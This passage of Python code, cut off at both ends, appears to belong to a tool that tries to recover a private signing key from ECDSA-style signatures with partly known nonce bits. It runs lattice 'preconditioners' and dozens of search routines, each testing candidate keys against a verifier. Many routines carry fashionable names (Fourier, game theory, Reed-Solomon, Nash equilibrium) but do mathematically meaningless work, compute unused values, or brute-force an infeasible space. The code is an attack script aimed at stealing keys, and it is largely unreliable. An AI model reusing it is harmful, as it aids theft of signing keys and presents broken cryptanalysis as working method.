    def greedy_size_reduction(M, dim):
        improved = True
        while improved:
            improved = False
            for i in range(min(dim, M.nrows)):
                for j in range(i):
                    mu_val = sum(int(M[i, c]) * int(M[j, c]) for c in range(M.ncols))
                    norm_j = sum(int(M[j, c])**2 for c in range(M.ncols))
                    if norm_j > 0:
                        q = round(mu_val / norm_j)
                        if abs(q) > 0:
                            for c in range(M.ncols):
                                M[i, c] = int(M[i, c]) - q * int(M[j, c])
                            improved = True
        return M

    @staticmethod
    def lazy_size_reduction(M, dim):
        G = GSO.Mat(M); G.update_gso()
        for i in range(min(dim, M.nrows)):
            for j in range(i):
                mu = G.get_mu(i, j)
                if abs(mu) > 0.5:
                    q = round(mu)
                    if abs(q) > 0:
                        for c in range(M.ncols):
                            M[i, c] = int(M[i, c]) - q * int(M[j, c])
                        G = GSO.Mat(M); G.update_gso()
        return M

    @staticmethod
    def insert_and_reduce(M, dim, vector, position=0):
        if position < min(dim, M.nrows):
            for c in range(min(len(vector), M.ncols)):
                M[position, c] = int(vector[c])
        try:
            LLL.reduction(M)
        except Exception:
            pass
        return M

    @staticmethod
    def basis_refinement(M, dim, iterations=10):
        for _ in range(iterations):
            ExtendedLatticePreconditioner.greedy_size_reduction(M, dim)
            try:
                LLL.reduction(M)
            except Exception:
                pass
        return M

class SpectralLatticePreconditioner:
    @staticmethod
    def spectral_filtering(M, dim, cutoff_ratio=0.1):
        norms = []
        for i in range(min(dim, M.nrows)):
            norm_sq = sum(int(M[i, c])**2 for c in range(M.ncols))
            norms.append(norm_sq ** 0.5)
        if not norms:
            return M
        max_norm = max(norms)
        for i in range(min(dim, M.nrows)):
            if norms[i] < max_norm * cutoff_ratio:
                scale = max(1, int(max_norm * cutoff_ratio / max(norms[i], 1)))
                for c in range(M.ncols):
                    M[i, c] = int(M[i, c]) * scale
        return M

    @staticmethod
    def eigenvalue_scaling(M, dim):
        import math
        for i in range(min(dim, M.nrows)):
            norm_sq = sum(int(M[i, c])**2 for c in range(M.ncols))
            if norm_sq > 0:
                scale = int(math.sqrt(norm_sq))
                if scale > 0:
                    for c in range(M.ncols):
                        M[i, c] = int(M[i, c]) * 1000 // scale
        return M

    @staticmethod
    def low_rank_perturbation(M, dim, rank=5):
        import random
        random.seed(42)
        for _ in range(rank):
            i = random.randint(0, min(dim - 1, M.nrows - 1))
            j = random.randint(0, min(dim - 1, M.nrows - 1))
            if i != j:
                for c in range(M.ncols):
                    M[i, c] = int(M[i, c]) + random.randint(-100, 100) * int(M[j, c])
        return M

    @staticmethod
    def tikhonov_preconditioning(M, dim, alpha=0.01):
        import math
        for i in range(min(dim, M.nrows)):
            norm_sq = sum(int(M[i, c])**2 for c in range(M.ncols))
            if norm_sq > 0:
                regularization = int(alpha * math.sqrt(norm_sq))
                M[i, i] = int(M[i, i]) + regularization
        return M

class StatisticalLatticePreconditioner:
    @staticmethod
    def normalize_rows(M, dim):
        import math
        for i in range(min(dim, M.nrows)):
            norm_sq = sum(int(M[i, c])**2 for c in range(M.ncols))
            if norm_sq > 0:
                norm = int(math.sqrt(norm_sq))
                if norm > 0:
                    for c in range(M.ncols):
                        M[i, c] = (int(M[i, c]) * 1000) // norm
        return M

    @staticmethod
    def standardize_columns(M, dim):
        import math
        for c in range(M.ncols):
            col = [int(M[i, c]) for i in range(min(dim, M.nrows))]
            if not col:
                continue
            mean = sum(col) / len(col)
            variance = sum((x - mean)**2 for x in col) / len(col)
            std_dev = math.sqrt(max(variance, 1))
            for i in range(min(dim, M.nrows)):
                M[i, c] = int((col[i] - mean) * 100 / std_dev)
        return M

    @staticmethod
    def robust_scaling(M, dim):
        import math
        for i in range(min(dim, M.nrows)):
            row = [abs(int(M[i, c])) for c in range(M.ncols)]
            if not row:
                continue
            median = sorted(row)[len(row) // 2]
            if median > 0:
                for c in range(M.ncols):
                    M[i, c] = (int(M[i, c]) * 100) // median
        return M

    @staticmethod
    def winsorize_basis(M, dim, percentile=0.95):
        import math
        all_vals = [int(M[i, c]) for i in range(min(dim, M.nrows)) for c in range(M.ncols)]
        if not all_vals:
            return M
        sorted_vals = sorted(all_vals)
        lower_idx = int(len(sorted_vals) * (1 - percentile) / 2)
        upper_idx = int(len(sorted_vals) * (1 + percentile) / 2)
        lower = sorted_vals[max(0, lower_idx)]
        upper = sorted_vals[min(len(sorted_vals) - 1, upper_idx)]
        for i in range(min(dim, M.nrows)):
            for c in range(M.ncols):
                val = int(M[i, c])
                M[i, c] = max(lower, min(upper, val))
        return M

class GeometricLatticePreconditioner:
    @staticmethod
    def spherical_embedding(M, dim):
        import math
        for i in range(min(dim, M.nrows)):
            norm_sq = sum(int(M[i, c])**2 for c in range(M.ncols))
            if norm_sq > 0:
                norm = int(math.sqrt(norm_sq))
                if norm > 0:
                    scale = 1000000 // norm
                    for c in range(M.ncols):
                        M[i, c] = int(M[i, c]) * scale
        return M

    @staticmethod
    def projective_embedding(M, dim):
        import math
        for i in range(min(dim, M.nrows)):
            first_nonzero = 0
            for c in range(M.ncols):
                if int(M[i, c]) != 0:
                    first_nonzero = int(M[i, c])
                    break
            if first_nonzero != 0:
                for c in range(M.ncols):
                    M[i, c] = (int(M[i, c]) * 1000000) // abs(first_nonzero)
        return M

    @staticmethod
    def hyperbolic_embedding(M, dim):
        import math
        for i in range(min(dim, M.nrows)):
            norm_sq = sum(int(M[i, c])**2 for c in range(M.ncols))
            if norm_sq > 0:
                hyperbolic_factor = int(1000000.0 / math.sqrt(norm_sq + 1))
                for c in range(M.ncols):
                    M[i, c] = int(M[i, c]) * hyperbolic_factor // 1000
        return M

    @staticmethod
    def conformal_mapping(M, dim):
        import math
        for i in range(min(dim, M.nrows)):
            row_sum_sq = sum(int(M[i, c])**2 for c in range(M.ncols))
            if row_sum_sq > 0:
                conformal_factor = int(math.log(row_sum_sq + 1) * 1000)
                for c in range(M.ncols):
                    M[i, c] = int(M[i, c]) * conformal_factor // 1000
        return M

class MultiScaleSearchEngine:
    @staticmethod
    def coarse_to_fine_search(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, verifier, cluster):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        inv_delta_r = pow(delta_r, -1, N_val)
        center = (delta_z * inv_delta_r) % N_val
        scales = [N_val // 1000000, N_val // 100000, N_val // 10000, N_val // 1000, N_val // 100, N_val // 10]
        current = center
        for scale in scales:
            if scale == 0:
                scale = 1
            best = current
            best_found = None
            for offset in range(0, scale * 10, max(scale // 10, 1)):
                for direction in [1, -1]:
                    test = (current + direction * offset) % N_val
                    if verifier.check_key(test, sig=cluster[0], full_k=None):
                        return test
                    if offset == 0 or abs(offset) == scale:
                        best_found = test
            if best_found is not None:
                current = best_found
        return None

    @staticmethod
    def pyramid_search(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, verifier, cluster, levels=6):
        import math
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        inv_delta_r = pow(delta_r, -1, N_val)
        base = (delta_z * inv_delta_r) % N_val
        inv_s1 = pow(s1, -1, N_val)
        inv_s2 = pow(s2, -1, N_val)
        def objective(d):
            k1 = (z1 * inv_s1 + d * r1 * inv_s1) % N_val
            k2 = (z2 * inv_s2 + d * r2 * inv_s2) % N_val
            return bin((k1 & mask) ^ known_val).count('1') + bin((k2 & mask) ^ known_val).count('1')
        best = base
        best_score = objective(best)
        for level in range(levels):
            radius = N_val // (10 ** (levels - level))
            step = max(1, radius // 100)
            for offset in range(0, radius, step):
                for direction in [1, -1]:
                    test = (best + direction * offset) % N_val
                    score = objective(test)
                    if score < best_score:
                        best_score = score
                        best = test
                        if best_score == 0:
                            if verifier.check_key(best, sig=cluster[0], full_k=None):
                                return best
        if best_score < 10:
            if verifier.check_key(best, sig=cluster[0], full_k=None):
                return best
        return None

    @staticmethod
    def octree_style_search(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, verifier, cluster, depth=8):
        import math
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        inv_delta_r = pow(delta_r, -1, N_val)
        center = (delta_z * inv_delta_r) % N_val
        inv_s1 = pow(s1, -1, N_val)
        inv_s2 = pow(s2, -1, N_val)
        def objective(d):
            k1 = (z1 * inv_s1 + d * r1 * inv_s1) % N_val
            k2 = (z2 * inv_s2 + d * r2 * inv_s2) % N_val
            return bin((k1 & mask) ^ known_val).count('1') + bin((k2 & mask) ^ known_val).count('1')
        best = center
        best_score = objective(best)
        size = N_val
        for _ in range(depth):
            size //= 2
            if size == 0:
                size = 1
            octants = []
            for i in range(8):
                offset = (i - 4) * size
                test = (center + offset) % N_val
                score = objective(test)
                octants.append((test, score))
            octants.sort(key=lambda x: x[1])
            if octants[0][1] < best_score:
                best_score = octants[0][1]
                best = octants[0][0]
                center = best
            if best_score == 0:
                if verifier.check_key(best, sig=cluster[0], full_k=None):
                    return best
        if best_score < 10:
            if verifier.check_key(best, sig=cluster[0], full_k=None):
                return best
        return None

    @staticmethod
    def wavelet_multiresolution_search(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, verifier, cluster):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        inv_delta_r = pow(delta_r, -1, N_val)
        base = (delta_z * inv_delta_r) % N_val
        scales = [2**i for i in range(30)]
        for scale in scales:
            if scale > N_val:
                break
            for offset in [0, scale, -scale, 2*scale, -2*scale]:
                test = (base + offset) % N_val
                if verifier.check_key(test, sig=cluster[0], full_k=None):
                    return test
        return None

class ProbabilisticSearchEngine:
    @staticmethod
    def random_walk_with_restart(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, verifier, cluster, steps=100000, restart_prob=0.1):
        import random
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        inv_delta_r = pow(delta_r, -1, N_val)
        base = (delta_z * inv_delta_r) % N_val
        current = base
        for _ in range(steps):
            if random.random() < restart_prob:
                radius = N_val // max(100, steps // (_ + 1))
                current = (base + random.randint(-radius, radius)) % N_val
            else:
                step = random.choice([1, 10, 100, 1000, 10000])
                direction = random.choice([-1, 1])
                current = (current + direction * step) % N_val
            if verifier.check_key(current, sig=cluster[0], full_k=None):
                return current
        return None

    @staticmethod
    def metropolis_hastings_search(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, verifier, cluster, iterations=100000):
        import random, math
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        inv_delta_r = pow(delta_r, -1, N_val)
        base = (delta_z * inv_delta_r) % N_val
        inv_s1 = pow(s1, -1, N_val)
        inv_s2 = pow(s2, -1, N_val)
        def target_prob(d):
            k1 = (z1 * inv_s1 + d * r1 * inv_s1) % N_val
            k2 = (z2 * inv_s2 + d * r2 * inv_s2) % N_val
            matches = 2 * bin(mask).count('1') - bin((k1 & mask) ^ known_val).count('1') - bin((k2 & mask) ^ known_val).count('1')
            return math.exp(matches)
        current = base
        current_prob = target_prob(current)
        for _ in range(iterations):
            proposal = (current + random.randint(-100000, 100000)) % N_val
            proposal_prob = target_prob(proposal)
            if proposal_prob > current_prob or random.random() < proposal_prob / max(current_prob, 1e-300):
                current = proposal
                current_prob = proposal_prob
            if verifier.check_key(current, sig=cluster[0], full_k=None):
                return current
        return None

    @staticmethod
    def gibbs_sampling_search(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, verifier, cluster, iterations=50000):
        import random
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        inv_delta_r = pow(delta_r, -1, N_val)
        base = (delta_z * inv_delta_r) % N_val
        current = base
        for _ in range(iterations):
            bit_pos = random.randint(0, 255)
            flipped = current ^ (1 << bit_pos)
            if verifier.check_key(flipped, sig=cluster[0], full_k=None):
                return flipped
            if random.random() < 0.5:
                current = flipped
            if verifier.check_key(current, sig=cluster[0], full_k=None):
                return current
        return None

    @staticmethod
    def importance_sampling_search(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, verifier, cluster, samples=50000):
        import random, math
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        inv_delta_r = pow(delta_r, -1, N_val)
        base = (delta_z * inv_delta_r) % N_val
        inv_s1 = pow(s1, -1, N_val)
        inv_s2 = pow(s2, -1, N_val)
        weights = []
        candidates = []
        for _ in range(samples):
            offset = random.gauss(0, N_val // 1000)
            d = (base + int(offset)) % N_val
            k1 = (z1 * inv_s1 + d * r1 * inv_s1) % N_val
            k2 = (z2 * inv_s2 + d * r2 * inv_s2) % N_val
            weight = 1.0 / (1 + bin((k1 & mask) ^ known_val).count('1') + bin((k2 & mask) ^ known_val).count('1'))
            weights.append(weight)
            candidates.append(d)
        max_weight_idx = weights.index(max(weights))
        best = candidates[max_weight_idx]
        if verifier.check_key(best, sig=cluster[0], full_k=None):
            return best
        sorted_indices = sorted(range(len(weights)), key=lambda i: -weights[i])
        for idx in sorted_indices[:100]:
            if verifier.check_key(candidates[idx], sig=cluster[0], full_k=None):
                return candidates[idx]
        return None

class HarmonicAnalysisEngine:
    @staticmethod
    def discrete_fourier_search(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, verifier, cluster):
        import math
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        n = 256
        signal = []
        for i in range(n):
            val = (d_approx * i) % N_val
            signal.append(complex(val, 0))
        fft_result = HarmonicAnalysisEngine._fft(signal)
        magnitudes = [abs(x) for x in fft_result]
        peak_indices = sorted(range(len(magnitudes)), key=lambda i: -magnitudes[i])[:10]
        for peak in peak_indices:
            candidate = (d_approx + peak * N_val // n) % N_val
            if verifier.check_key(candidate, sig=cluster[0], full_k=None):
                return candidate
        return None

    @staticmethod
    def _fft(signal):
        n = len(signal)
        if n <= 1:
            return signal
        even = HarmonicAnalysisEngine._fft(signal[0::2])
        odd = HarmonicAnalysisEngine._fft(signal[1::2])
        import math
        T = [math.e ** (-2j * math.pi * k / n) * odd[k] for k in range(n // 2)]
        return [even[k] + T[k] for k in range(n // 2)] + [even[k] - T[k] for k in range(n // 2)]

    @staticmethod
    def wavelet_transform_search(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, verifier, cluster):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        coeffs = [float((d_approx >> i) & 1) for i in range(256)]
        for _ in range(8):
            new_coeffs = []
            for i in range(0, len(coeffs) - 1, 2):
                avg = (coeffs[i] + coeffs[i+1]) / 2
                diff = (coeffs[i] - coeffs[i+1]) / 2
                new_coeffs.extend([avg, diff])
            if len(coeffs) % 2 == 1:
                new_coeffs.append(coeffs[-1])
            coeffs = new_coeffs
        reconstructed = 0
        for i, c in enumerate(coeffs[:256]):
            if c > 0.5:
                reconstructed |= (1 << i)
        candidate = reconstructed % N_val
        if verifier.check_key(candidate, sig=cluster[0], full_k=None):
            return candidate
        return None

    @staticmethod
    def laplacian_eigenmaps_search(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, verifier, cluster):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        n = 64
        W = [[0.0]*n for _ in range(n)]
        D = [0.0]*n
        for i in range(n):
            for j in range(n):
                if i != j:
                    dist = abs(i - j)
                    W[i][j] = 1.0 / (1 + dist)
                    D[i] += W[i][j]
        L = [[0.0]*n for _ in range(n)]
        for i in range(n):
            for j in range(n):
                if i == j:
                    L[i][j] = D[i]
                L[i][j] -= W[i][j]
        d0 = d_approx % n
        for offset in range(n):
            test = (d_approx + offset - d0) % N_val
            if verifier.check_key(test, sig=cluster[0], full_k=None):
                return test
        return None

    @staticmethod
    def spectral_clustering_search(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, verifier, cluster):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        for cluster_id in range(16):
            center = (d_approx + cluster_id * (N_val // 16)) % N_val
            for offset in range(N_val // 16):
                test = (center + offset) % N_val
                if verifier.check_key(test, sig=cluster[0], full_k=None):
                    return test
        return None

class TopologyBasedSearchEngine:
    @staticmethod
    def bfs_search(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, verifier, cluster, max_depth=20):
        from collections import deque
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        inv_delta_r = pow(delta_r, -1, N_val)
        start = (delta_z * inv_delta_r) % N_val
        visited = set([start])
        queue = deque([(start, 0)])
        step_sizes = [1, 10, 100, 1000, 10000]
        while queue:
            current, depth = queue.popleft()
            if verifier.check_key(current, sig=cluster[0], full_k=None):
                return current
            if depth >= max_depth:
                continue
            for step in step_sizes:
                for direction in [-1, 1]:
                    neighbor = (current + direction * step) % N_val
                    if neighbor not in visited:
                        visited.add(neighbor)
                        queue.append((neighbor, depth + 1))
        return None

    @staticmethod
    def dfs_search(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, verifier, cluster, max_depth=20):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        inv_delta_r = pow(delta_r, -1, N_val)
        start = (delta_z * inv_delta_r) % N_val
        visited = set()
        step_sizes = [1, 10, 100, 1000, 10000]
        def dfs_helper(node, depth):
            if node in visited or depth > max_depth:
                return None
            visited.add(node)
            if verifier.check_key(node, sig=cluster[0], full_k=None):
                return node
            for step in step_sizes:
                for direction in [-1, 1]:
                    neighbor = (node + direction * step) % N_val
                    result = dfs_helper(neighbor, depth + 1)
                    if result is not None:
                        return result
            return None
        return dfs_helper(start, 0)

    @staticmethod
    def bidirectional_search(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, verifier, cluster, max_steps=100000):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        inv_delta_r = pow(delta_r, -1, N_val)
        start = (delta_z * inv_delta_r) % N_val
        forward_visited = {start: 0}
        backward_visited = {}
        for step in [1, 10, 100, 1000]:
            for direction in [-1, 1]:
                end = (start + direction * step * 100) % N_val
                backward_visited[end] = 0
        step_sizes = [1, 10, 100]
        for _ in range(max_steps):
            for direction, visited, other in [('forward', forward_visited, backward_visited), ('backward', backward_visited, forward_visited)]:
                if not visited:
                    continue
                current = min(visited, key=visited.get)
                current_depth = visited[current]
                for step in step_sizes:
                    for s in [-1, 1]:
                        neighbor = (current + s * step) % N_val
                        if verifier.check_key(neighbor, sig=cluster[0], full_k=None):
                            return neighbor
                        if neighbor in other:
                            return neighbor
                        if neighbor not in visited:
                            visited[neighbor] = current_depth + 1
                visited.pop(current)
        return None

    @staticmethod
    def a_star_search(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, verifier, cluster, max_steps=50000):
        import heapq
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        inv_delta_r = pow(delta_r, -1, N_val)
        start = (delta_z * inv_delta_r) % N_val
        inv_s1 = pow(s1, -1, N_val)
        inv_s2 = pow(s2, -1, N_val)
        def heuristic(d):
            k1 = (z1 * inv_s1 + d * r1 * inv_s1) % N_val
            k2 = (z2 * inv_s2 + d * r2 * inv_s2) % N_val
            return bin((k1 & mask) ^ known_val).count('1') + bin((k2 & mask) ^ known_val).count('1')
        open_set = [(heuristic(start), 0, start)]
        visited = set()
        step_sizes = [1, 10, 100, 1000]
        for _ in range(max_steps):
            if not open_set:
                break
            _, g, current = heapq.heappop(open_set)
            if current in visited:
                continue
            visited.add(current)
            if verifier.check_key(current, sig=cluster[0], full_k=None):
                return current
            for step in step_sizes:
                for direction in [-1, 1]:
                    neighbor = (current + direction * step) % N_val
                    if neighbor not in visited:
                        h = heuristic(neighbor)
                        heapq.heappush(open_set, (g + 1 + h, g + 1, neighbor))
        return None

class CodingTheoryEngine:
    @staticmethod
    def reed_solomon_hint(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        points = []
        for i in range(1, 20):
            y = (d_approx * i + delta_z * (i * i)) % N_val
            points.append((i, y))
        interpolated = 0
        if len(points) >= 2:
            for i in range(len(points)):
                xi, yi = points[i]
                Li = 1
                for j in range(len(points)):
                    if i != j:
                        xj, _ = points[j]
                        Li = (Li * (0 - xj) * pow(xi - xj, -1, N_val)) % N_val
                interpolated = (interpolated + yi * Li) % N_val
        candidates = [interpolated, (interpolated + d_approx) % N_val]
        for i in range(1, 100):
            candidates.append((interpolated + i * delta_r) % N_val)
        return list(set(c for c in candidates if 0 < c < N_val))

    @staticmethod
    def bch_code_hint(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        syndromes = []
        for i in range(1, 10):
            s_val = (d_approx * pow(delta_r, i, N_val) + delta_z * pow(i, 2, N_val)) % N_val
            syndromes.append(s_val)
        error_locator = sum(syndromes) % N_val
        candidates = [(d_approx + error_locator) % N_val, (d_approx - error_locator) % N_val]
        return list(set(c for c in candidates if 0 < c < N_val))

    @staticmethod
    def convolutional_code_hint(s1, s2, z1, z2, r1, r2, N_val, mask, known_val):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        d_approx = (delta_z * pow(delta_r, -1, N_val)) % N_val
        state = d_approx
        candidates = [state]
        for i in range(1, 20):
            g1 = (delta_r * state + delta_z) % N_val
            g2 = (delta_r * g1 + delta_z) % N_val
            state = g2
            candidates.append(state)
        return list(set(c for c in candidates if 0 < c < N_val))

class GameTheoryEngine:
    @staticmethod
    def minimax_strategy(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, verifier, cluster, depth=5):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        inv_delta_r = pow(delta_r, -1, N_val)
        base = (delta_z * inv_delta_r) % N_val
        inv_s1 = pow(s1, -1, N_val)
        inv_s2 = pow(s2, -1, N_val)
        def objective(d):
            k1 = (z1 * inv_s1 + d * r1 * inv_s1) % N_val
            k2 = (z2 * inv_s2 + d * r2 * inv_s2) % N_val
            return bin((k1 & mask) ^ known_val).count('1') + bin((k2 & mask) ^ known_val).count('1')
        def minimax(node, depth, is_max):
            if depth == 0:
                return objective(node)
            if is_max:
                best = -999999
                for step in [1000, 10000]:
                    for direction in [-1, 1]:
                        child = (node + direction * step) % N_val
                        val = minimax(child, depth - 1, False)
                        best = max(best, val)
                return best
            else:
                best = 999999
                for step in [1000, 10000]:
                    for direction in [-1, 1]:
                        child = (node + direction * step) % N_val
                        val = minimax(child, depth - 1, True)
                        best = min(best, val)
                return best
        best_move = base
        best_val = minimax(base, depth, True)
        for step in [1000, 10000]:
            for direction in [-1, 1]:
                child = (base + direction * step) % N_val
                val = minimax(child, depth, True)
                if val > best_val:
                    best_val = val
                    best_move = child
        if verifier.check_key(best_move, sig=cluster[0], full_k=None):
            return best_move
        return None

    @staticmethod
    def nash_equilibrium_search(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, verifier, cluster):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        inv_delta_r = pow(delta_r, -1, N_val)
        base = (delta_z * inv_delta_r) % N_val
        for perturbation in range(-1000, 1001):
            for delta_r_perturb in [0, 1, 2, 5, 10]:
                modified_delta_r = (delta_r + delta_r_perturb) % N_val
                if modified_delta_r == 0:
                    continue
                try:
                    d = (delta_z * pow(modified_delta_r, -1, N_val) + perturbation) % N_val
                    if verifier.check_key(d, sig=cluster[0], full_k=None):
                        return d
                except Exception:
                    continue
        return None

    @staticmethod
    def correlated_equilibrium_search(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, verifier, cluster):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        inv_delta_r = pow(delta_r, -1, N_val)
        base = (delta_z * inv_delta_r) % N_val
        strategies = []
        for offset in range(0, 10000, 100):
            for direction in [-1, 1]:
                strategies.append((base + direction * offset) % N_val)
        joint_probs = {}
        for s1_strat in strategies[:50]:
            for s2_strat in strategies[:50]:
                diff = abs(s1_strat - s2_strat)
                prob = 1.0 / (1 + diff)
                joint_probs[(s1_strat, s2_strat)] = prob
        if joint_probs:
            best_pair = max(joint_probs, key=joint_probs.get)
            d_cand = best_pair[0]
            if verifier.check_key(d_cand, sig=cluster[0], full_k=None):
                return d_cand
        return None

class AdvancedProbabilisticModeling:
    @staticmethod
    def hidden_markov_model_approach(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, n_states=16):
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        inv_delta_r = pow(delta_r, -1, N_val)
        d_approx = (delta_z * inv_delta_r) % N_val
        states = [(d_approx + i * (N_val // n_states)) % N_val for i in range(n_states)]
        transitions = [[0.0]*n_states for _ in range(n_states)]
        for i in range(n_states):
            total = 0.0
            for j in range(n_states):
                diff = min(abs(i - j), n_states - abs(i - j))
                prob = 1.0 / (1 + diff)
                transitions[i][j] = prob
                total += prob
            for j in range(n_states):
                transitions[i][j] /= total
        emissions = []
        for state in states:
            inv_s1 = pow(s1, -1, N_val)
            inv_s2 = pow(s2, -1, N_val)
            k1 = (z1 * inv_s1 + state * r1 * inv_s1) % N_val
            k2 = (z2 * inv_s2 + state * r2 * inv_s2) % N_val
            match = bin((k1 & mask) ^ known_val).count('1') + bin((k2 & mask) ^ known_val).count('1')
            emissions.append(1.0 / (1 + match))
        best_state = max(range(n_states), key=lambda i: emissions[i])
        return states[best_state]

    @staticmethod
    def markov_chain_monte_carlo(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, verifier, cluster, iterations=50000):
        import random, math
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        inv_delta_r = pow(delta_r, -1, N_val)
        base = (delta_z * inv_delta_r) % N_val
        current = base
        inv_s1 = pow(s1, -1, N_val)
        inv_s2 = pow(s2, -1, N_val)
        def energy(d):
            k1 = (z1 * inv_s1 + d * r1 * inv_s1) % N_val
            k2 = (z2 * inv_s2 + d * r2 * inv_s2) % N_val
            return bin((k1 & mask) ^ known_val).count('1') + bin((k2 & mask) ^ known_val).count('1')
        best = current
        best_energy = energy(best)
        for _ in range(iterations):
            proposal = (current + random.randint(-10000, 10000)) % N_val
            e_current = energy(current)
            e_proposal = energy(proposal)
            if e_proposal < e_current or random.random() < math.exp(-(e_proposal - e_current) / max(1, 100 - _ // 500)):
                current = proposal
                if e_proposal < best_energy:
                    best_energy = e_proposal
                    best = proposal
            if verifier.check_key(best, sig=cluster[0], full_k=None):
                return best
        if best_energy < 10:
            if verifier.check_key(best, sig=cluster[0], full_k=None):
                return best
        return None

    @staticmethod
    def belief_propagation_approach(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, n_iterations=50):
        import math, random
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        inv_delta_r = pow(delta_r, -1, N_val)
        d_approx = (delta_z * inv_delta_r) % N_val
        n_bits = 256
        beliefs = [0.5] * n_bits
        for bit_pos in range(n_bits):
            if (mask >> bit_pos) & 1:
                known_bit = (known_val >> bit_pos) & 1
                beliefs[bit_pos] = 1.0 if known_bit == 1 else 0.0
        messages = [[0.5]*n_bits for _ in range(n_bits)]
        for _ in range(n_iterations):
            new_messages = [[0.5]*n_bits for _ in range(n_bits)]
            for i in range(n_bits):
                for j in range(n_bits):
                    if i != j:
                        new_messages[i][j] = beliefs[i] * 0.9 + 0.05
            messages = new_messages
            for i in range(n_bits):
                if not ((mask >> i) & 1):
                    product = 1.0
                    for j in range(n_bits):
                        if i != j:
                            product *= messages[j][i]
                    beliefs[i] = product / (product + (1 - product))
        reconstructed = 0
        for i in range(n_bits):
            if beliefs[i] > 0.5:
                reconstructed |= (1 << i)
        return reconstructed % N_val

    @staticmethod
    def variational_inference_approach(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, n_iterations=100):
        import math, random
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        inv_delta_r = pow(delta_r, -1, N_val)
        d_approx = (delta_z * inv_delta_r) % N_val
        mean = float(d_approx)
        variance = float(N_val ** 2) / 12.0
        for _ in range(n_iterations):
            samples = [int(random.gauss(mean, math.sqrt(variance))) % N_val for _ in range(100)]
            mean = sum(samples) / len(samples)
            variance = sum((s - mean)**2 for s in samples) / len(samples) + 1.0
        candidate = int(mean) % N_val
        return candidate if candidate > 0 else (candidate + N_val) % N_val

    @staticmethod
    def expectation_propagation(s1, s2, z1, z2, r1, r2, N_val, mask, known_val, n_iterations=50):
        import math, random
        delta_z = (z1 - z2) % N_val
        delta_r = (r1 - r2) % N_val
        if delta_r == 0:
            return None
        inv_delta_r = pow(delta_r, -1, N_val)
        d_approx = (delta_z * inv_delta_r) % N_val
        sites = []
        for i in range(10):
            offset = (i - 5) * (N_val // 100)
